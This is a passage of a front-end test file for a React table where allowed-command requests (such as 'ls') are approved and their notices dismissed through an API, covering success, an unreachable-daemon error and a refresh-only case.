    expect(await screen.findByText(/request notice was removed from the list/i)).toBeInTheDocument();
    expect(screen.queryByText(/catches up/i)).toBeNull();
    expect(dismisses()).toEqual([{ url: 'POST /api/modules/machine/dismiss-notice', body: { machine: REPORTER, id: NOTICE_ID }, headers: expect.anything() }]);
    expect(screen.queryByLabelText('Admin passphrase')).toBeNull();
    expect(onRefresh).toHaveBeenCalledWith('requests');
    await userEvent.click(screen.getByRole('button', { name: 'Close' }));
    expect(screen.queryByRole('table')).toBeNull();
  });

  it('when the notice cannot be removed it says so and names the way out (Dismiss on the row), the row stays', async () => {
    answers.context = context({ current: allowedPolicy() });
    dismissFails = 'the daemon is not reachable';
    render(<AllowRequestsTable rows={[NOTICE_ROW]} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByText(/could not be removed.*the daemon is not reachable.*Dismiss/is)).toBeInTheDocument();
    await userEvent.click(screen.getByRole('button', { name: 'Close' }));
    expect(within(screen.getByRole('table')).getByText('ls')).toBeInTheDocument();
  });

  it('a row of this machine (no notice) is not dismissed: it only asks the page to refresh', async () => {
    answers.context = context({ current: allowedPolicy() });
    const onRefresh = vi.fn(async () => undefined);
    render(<AllowRequestsTable rows={[ROWS[1] as PendingRequestRow]} allow={ALLOW} onRefresh={onRefresh} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByText(/already allowed/i)).toBeInTheDocument();
    expect(dismisses()).toEqual([]);
    expect(onRefresh).toHaveBeenCalledWith('requests');
  });
});
